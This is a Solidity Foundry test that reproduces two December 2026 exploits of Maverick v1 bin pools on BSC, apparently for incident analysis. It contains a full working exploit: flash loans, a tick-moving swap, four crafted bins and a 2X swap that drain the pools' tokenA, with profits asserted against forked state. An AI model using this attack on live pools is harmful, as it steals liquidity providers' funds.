// SPDX-License-Identifier: UNLICENSED
pragma solidity ^0.8.15;

import "../basetest.sol";

// @KeyInfo - Total Lost : ~480 USD in two transactions of one sender
//   tx 1: the USDT/USDC pool lost 267.63 USDT and 7.29 USDC (all its USDC; it was left with 7.30 of its 274.93 USDT)
//   tx 2: the ETH/USDC pool lost 0.14674 ETH and 5.18 USDC (it was left with 0.0033 of its 0.15005 ETH)
// Attacker : https://bscscan.com/address/0x2323cd8e8fd329374e79299d69fe76fc62ccff9d
// Attack Contract : tx 1 https://bscscan.com/address/0x674e40ad82a0829a09964ae5e11d49e4cf5d4c6b,
//                   tx 2 https://bscscan.com/address/0x97fe12b77fe8bffe06be09f0ecdd189a8a6147e5 (each created in its attack tx)
// Vulnerable Contract : https://bscscan.com/address/0xf7cfca5380452540ee6cbbba4fb6267073ae2f0a
//                       https://bscscan.com/address/0xfa711a7c0a72d419a7c5032e261d1900cb9f9b30
// Attack Tx : https://bscscan.com/tx/0xa5700ca8d4e6d01a3f4af083fdee0cf1f03cf1ba2bbf2235a917508fcace5485 (block 137300602, 2026-12-04 02:24:47 UTC)
//             https://bscscan.com/tx/0x7826656def6536d1a2ce1eb085f1d9a5b06e7a64c44df80b8321239fe022e3a0 (block 137301077, 2026-12-04 02:28:21 UTC)

// @Info
// Vulnerable Contract Code : https://bscscan.com/address/0xf7cfca5380452540ee6cbbba4fb6267073ae2f0a#code (Maverick v1 USDT/USDC pool)
//                            https://bscscan.com/address/0xfa711a7c0a72d419a7c5032e261d1900cb9f9b30#code (Maverick v1 ETH/USDC pool)
//                            both unverified; same factory (0x76311728...) and same code size as the USDT/WBNB pool of MaverickBinPool_exp.sol
// Victim : LPs of the two pools (e.g. position NFT #738 in the USDT/USDC pool, #1059 in the ETH/USDC pool)

// @Analysis
// Twitter Guy : https://x.com/_sikk718/status/2133222772788838461
//
// The flaw is the one of MaverickBinPool_exp.sol (tx 0x63d1605495..., 20 minutes earlier, another sender): at one tick the
// attack deposits four bins (kinds 0-3) with X of tokenA each. The kind-0 bin gets 1 wei of tokenB; the other three are
// sized 1000 wei of tokenA smaller, which leaves them with 0 tokenB. A tokenB-in swap for 2X of tokenA then pays out 2X
// but debits only the kind-0 bin: the three 0-tokenB bins keep their full tokenA. Removing the four bins returns 3X of
// tokenA and the tokenB paid, so the attack gets X of tokenA more than it put in. X is the pool's tokenA balance, i.e.
// what the other LPs' bins hold; those bins still record it but the pool no longer has it.
// Unlike the USDT/WBNB pool, these two pools were in ordinary use: the active tick (14 and -373) held other LPs'
// liquidity and the LPs' tokenB sat in the ticks just above. The attack therefore starts with an ordinary swap: it adds
// a tokenB-only bin at a tick above every LP bin (18 and -367), buys the pool's whole tokenB balance with tokenA at the
// pool's price (7.30 USDT for 7.29 USDC; 0.00331 ETH for 5.18 USDC), which moves the active tick up to its own bin, and
// removes that bin. After this every other LP bin holds tokenA only, below the active tick, and the four-bin step runs
// at the attacker's tick exactly as in the first incident. The pool's loss is X minus the tokenA paid for the tokenB.
// The swap in the pool is the attacker's own trade against its own bins; the value that is wrong is the pool's bin
// accounting, not a price read by another contract.
// Each transaction, as in its trace: a flash loan of tokenA (tx 1: 2,199.44 USDT from Moolah; tx 2: 1.2004 ETH from
// the PancakeSwap V3 ETH/USDC pool 0x539e0ebf..., fee 0.0006 ETH); part of it swapped to tokenB on PancakeSwap V2
// (824.79 USDT -> 818.30 USDC; 0.4502 ETH -> 713.03 USDC); the ordinary swap and the four-bin step above with the
// attacker's amounts (X = 274.929608129163978613 USDT and 0.150050193640950136 ETH); all the tokenB left sold back to
// tokenA on PancakeSwap V2; the loan repaid. The amounts are the attack contracts' call arguments in the traces.
// The attacker's profit is the tokenA the attack contract sent to the EOA (the last Transfer log of each receipt):
// 270,815,561,696,918,627,881 wei USDT and 147,142,175,923,950,250 wei ETH. It differs from the pool's loss because the
// tokenB is bought and sold on PancakeSwap.
// testExploit / testExploitEthPool: tx 1 / tx 2, each forked one block before its attack tx. Both profits match the
// receipts to the wei. The test contract's address already holds 26.54 USDT on BSC at block 137,300,601, so the USDT
// profit is the balance change.

interface IERC20 {
    function balanceOf(address) external view returns (uint256);
    function approve(address, uint256) external returns (bool);
    function transfer(address, uint256) external returns (bool);
}

interface IMaverickPool {
    struct AddLiquidityParams {
        uint8 kind;
        int32 pos;
        bool isDelta;
        uint128 deltaA;
        uint128 deltaB;
    }

    struct RemoveLiquidityParams {
        uint128 binId;
        uint128 amount;
    }

    function addLiquidity(uint256 tokenId, AddLiquidityParams[] calldata params, bytes calldata data)
        external
        returns (uint256, uint256, bytes memory);
    function removeLiquidity(address recipient, uint256 tokenId, RemoveLiquidityParams[] calldata params)
        external
        returns (uint256, uint256, bytes memory);
    function swap(address recipient, uint256 amount, bool tokenAIn, bool exactOutput, uint256 sqrtPriceLimit, bytes calldata data)
        external
        returns (uint256, uint256);
    function binPositions(int32 tick, uint256 kind) external view returns (uint128);
}

interface IPosition {
    function mint(address to) external returns (uint256);
}

interface IMoolah {
    function flashLoan(address token, uint256 assets, bytes calldata data) external;
}

interface IPancakeV3Pool {
    function flash(address recipient, uint256 amount0, uint256 amount1, bytes calldata data) external;
}

interface IPancakeRouter {
    function swapExactTokensForTokens(
        uint256 amountIn,
        uint256 amountOutMin,
        address[] calldata path,
        address to,
        uint256 deadline
    ) external returns (uint256[] memory);
}

contract MaverickBinPool02_exp is BaseTestWithBalanceLog {
    IERC20 constant USDT = IERC20(0x55d398326f99059fF775485246999027B3197955);
    IERC20 constant USDC = IERC20(0x8AC76a51cc950d9822D68b83fE1Ad97B32Cd580d);
    IERC20 constant ETH = IERC20(0x2170Ed0880ac9A755fd29B2688956BD959F933F8);
    IPosition constant POSITION = IPosition(0x23Aeaf001E5DF9d7410EE6C6916f502b7aC8e9D0);
    IMoolah constant MOOLAH = IMoolah(0x8F73b65B4caAf64FBA2aF91cC5D4a2A1318E5D8C);
    IPancakeV3Pool constant PANCAKE_V3_ETH_USDC = IPancakeV3Pool(0x539e0EBfffd39e54A0f7E5F8FEc40ade7933A664);
    IPancakeRouter constant ROUTER = IPancakeRouter(0x10ED43C718714eb63d5aA57B78B54704E256024E);
    // USDT/USDC pool: attack tx 1. tokenA USDT, tokenB USDC.
    IMaverickPool constant STABLE_POOL = IMaverickPool(0xf7cfCA5380452540eE6CBbbA4FB6267073Ae2F0a);
    // ETH/USDC pool: attack tx 2. tokenA ETH, tokenB USDC.
    IMaverickPool constant ETH_POOL = IMaverickPool(0xFA711a7C0a72D419A7c5032e261d1900Cb9f9B30);

    struct Step {
        IMaverickPool pool;
        IERC20 tokenA;
        IERC20 tokenB;
        int32 tick; // the attacker's tick, above every other LP's bin
        uint256 loan; // flash loan of tokenA
        uint256 aToB; // tokenA swapped to tokenB on PancakeSwap
        uint128 poolB; // the pool's tokenB, bought in the ordinary swap
        uint128 x; // the pool's tokenA, deposited in each of the four bins
    }

    Step step;
    bool payA; // which token the running swap pays in

    function setUp() public {
        vm.label(address(USDT), "USDT");
        vm.label(address(USDC), "USDC");
        vm.label(address(ETH), "ETH");
        vm.label(address(POSITION), "MaverickV1 Position");
        vm.label(address(MOOLAH), "Moolah");
        vm.label(address(PANCAKE_V3_ETH_USDC), "PancakeV3 ETH/USDC");
        vm.label(address(ROUTER), "PancakeRouterV2");
        vm.label(address(STABLE_POOL), "MaverickV1 USDT/USDC Pool");
        vm.label(address(ETH_POOL), "MaverickV1 ETH/USDC Pool");
    }

    function testExploit() public {
        vm.createSelectFork("bsc", 137_300_602 - 1);
        step = Step(
            STABLE_POOL,
            USDT,
            USDC,
            18,
            2_199_436_865_033_311_828_904,
            824_788_824_387_491_935_839,
            7_293_128_333_289_819_938,
            274_929_608_129_163_978_613
        );
        fundingToken = address(USDT);
        uint256 profit = run();
        assertEq(profit, 270_815_561_696_918_627_881);
    }

    function testExploitEthPool() public {
        vm.createSelectFork("bsc", 137_301_077 - 1);
        step = Step(
            ETH_POOL,
            ETH,
            USDC,
            -367,
            1_200_401_549_127_601_088,
            450_150_580_922_850_408,
            5_223_896_445_674_906_919,
            150_050_193_640_950_136
        );
        fundingToken = address(ETH);
        uint256 profit = run();
        assertEq(profit, 147_142_175_923_950_250);
    }

    // The fork is chosen inside each test, so the balance log wraps run() and not the test function.
    function run() internal balanceLog returns (uint256 profit) {
        IERC20 tokenA = step.tokenA;
        IERC20 tokenB = step.tokenB;
        address pool = address(step.pool);
        uint256 poolA = tokenA.balanceOf(pool);
        uint256 poolB = tokenB.balanceOf(pool);
        uint256 before = tokenA.balanceOf(address(this));

        if (pool == address(STABLE_POOL)) MOOLAH.flashLoan(address(USDT), step.loan, "");
        else PANCAKE_V3_ETH_USDC.flash(address(this), step.loan, 0, "");

        profit = tokenA.balanceOf(address(this)) - before;
        emit log_named_decimal_uint("pool tokenA lost", poolA - tokenA.balanceOf(pool), 18);
        emit log_named_decimal_uint("pool tokenB lost", poolB - tokenB.balanceOf(pool), 18);
        emit log_named_decimal_uint("pool tokenA left", tokenA.balanceOf(pool), 18);
        emit log_named_decimal_uint("attacker tokenA profit", profit, 18);
    }

    function onMoolahFlashLoan(uint256 assets, bytes calldata) external {
        require(msg.sender == address(MOOLAH));
        attack();
        USDT.approve(address(MOOLAH), assets);
    }

    function pancakeV3FlashCallback(uint256 fee0, uint256, bytes calldata) external {
        require(msg.sender == address(PANCAKE_V3_ETH_USDC));
        attack();
        ETH.transfer(msg.sender, step.loan + fee0);
    }

    function attack() internal {
        IMaverickPool pool = step.pool;
        IERC20 tokenA = step.tokenA;
        IERC20 tokenB = step.tokenB;

        // 0. Buy tokenB on PancakeSwap.
        sell(tokenA, tokenB, step.aToB);
        uint256 tokenId = POSITION.mint(address(this));

        // 1. Ordinary swap: a tokenB-only bin above every LP bin, buy the pool's tokenB with tokenA, remove the bin.
        // The active tick is now the attacker's and every other LP bin holds tokenA only.
        add(tokenId, 0, 0, step.poolB);
        payA = true;
        pool.swap(address(this), step.poolB, true, true, 0, "");
        remove(tokenId, 1);

        // 2. Four bins at that tick. Kind 0 takes X = the LPs' tokenA and 1 wei of tokenB. Kinds 1-3 are 1000 wei
        // smaller, which leaves them with no tokenB.
        add(tokenId, 0, step.x, 1);
        for (uint8 k = 1; k < 4; k++) add(tokenId, k, step.x - 1000, 100);

        // 3. Buy 2X of tokenA with tokenB at the pool's own price (the tokenB comes back with the kind-0 bin).
        payA = false;
        pool.swap(address(this), 2 * uint256(step.x), false, true, 0, "");

        // 4. Withdraw the four bins and sell all the tokenB back to tokenA on PancakeSwap.
        remove(tokenId, 4);
        sell(tokenB, tokenA, tokenB.balanceOf(address(this)));
    }

    function sell(IERC20 tokenIn, IERC20 tokenOut, uint256 amount) internal {
        tokenIn.approve(address(ROUTER), amount);
        address[] memory path = new address[](2);
        (path[0], path[1]) = (address(tokenIn), address(tokenOut));
        ROUTER.swapExactTokensForTokens(amount, 1, path, address(this), block.timestamp);
    }

    function add(uint256 tokenId, uint8 kind, uint128 a, uint128 b) internal {
        IMaverickPool.AddLiquidityParams[] memory p = new IMaverickPool.AddLiquidityParams[](1);
        p[0] = IMaverickPool.AddLiquidityParams(kind, step.tick, false, a, b);
        step.pool.addLiquidity(tokenId, p, "");
    }

    // Withdraws the bins of kinds 0..kinds-1 at the attacker's tick.
    function remove(uint256 tokenId, uint8 kinds) internal {
        IMaverickPool.RemoveLiquidityParams[] memory p = new IMaverickPool.RemoveLiquidityParams[](kinds);
        for (uint8 k = 0; k < kinds; k++) {
            p[k] = IMaverickPool.RemoveLiquidityParams(step.pool.binPositions(step.tick, k), type(uint128).max);
        }
        step.pool.removeLiquidity(address(this), tokenId, p);
    }

    function addLiquidityCallback(uint256 amountA, uint256 amountB, bytes calldata) external {
        require(msg.sender == address(step.pool));
        if (amountA > 0) step.tokenA.transfer(msg.sender, amountA);
        if (amountB > 0) step.tokenB.transfer(msg.sender, amountB);
    }

    function swapCallback(uint256 amountToPay, uint256, bytes calldata) external {
        require(msg.sender == address(step.pool));
        (payA ? step.tokenA : step.tokenB).transfer(msg.sender, amountToPay);
    }

    function onERC721Received(address, address, uint256, bytes calldata) external pure returns (bytes4) {
        return this.onERC721Received.selector;
    }
}
